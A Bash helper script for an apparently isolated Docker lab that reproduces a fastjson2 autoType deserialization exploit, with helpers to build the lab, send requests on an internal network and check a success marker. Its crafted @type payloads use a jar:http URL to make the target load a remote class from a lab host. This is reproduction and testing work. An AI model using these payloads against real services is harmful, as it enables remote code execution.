# Shared helpers for the fastjson2 autoType lab.
set -euo pipefail

PROJECT="${FJ2_PROJECT_NAME:-fj2-autotype}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
EVIDENCE="${HERE}/evidence"
NET="${PROJECT}_fj2lab"
CURL_IMAGE="${FJ2_CURL_IMAGE:-curlimages/curl:8.10.1}"

# The crafted @type. Dots become slashes inside the loader, so the host must be a
# single label with no dots: "artifact" qualifies.
# @type must be the LAST key in its object: fastjson2 rejects further field names after the
# type has been resolved. This is a payload-shape detail, not a defence.
PAYLOAD='{"pet":{"@type":"jar:http:..artifact:8000.probe!.POC"}}'
PAYLOAD_JACKSON='{"pet":{"@type":"jar:http:..artifact:8000.probeJ!.POCJ"}}'
PAYLOAD_LEGIT='{"pet":{"@type":"Dog","breed":"corgi"}}'
BENIGN='{"pet":{"@type":"Dog"}}'

compose() { docker compose -p "${PROJECT}" -f "${HERE}/compose.yml" "$@"; }

# Requests run INSIDE the internal network (the lab never exposes a port).
req() { # req <method> <path> [body]
  local method="$1" path="$2" body="${3:-}"
  if [ -n "${body}" ]; then
    docker run --rm --network "${NET}" "${CURL_IMAGE}" \
      -s -m 20 -X "${method}" -H 'Content-Type: application/json' \
      --data-binary "${body}" "http://target:8080${path}"
  else
    docker run --rm --network "${NET}" "${CURL_IMAGE}" -s -m 20 "http://target:8080${path}"
  fi
}

wait_ready() {
  local i
  for i in $(seq 1 40); do
    if req GET /info 2>/dev/null | grep -q fastjson2; then return 0; fi
    sleep 1
  done
  echo "target did not become ready" >&2
  compose logs target >&2 || true
  return 1
}

marker_set() { req GET /marker | grep -q '"markerSet":true'; }

banner() { printf '\n=== %s ===\n' "$*"; }

bring_up() { # bring_up [SAFE_MODE] [BASE_IMAGE]
  export LAB_SAFE_MODE="${1:-false}"
  export LAB_BASE_IMAGE="${2:-eclipse-temurin:8-jdk}"
  compose down -v >/dev/null 2>&1 || true
  compose up -d --build >/dev/null
  wait_ready
}

tear_down() { compose down -v >/dev/null 2>&1 || true; }
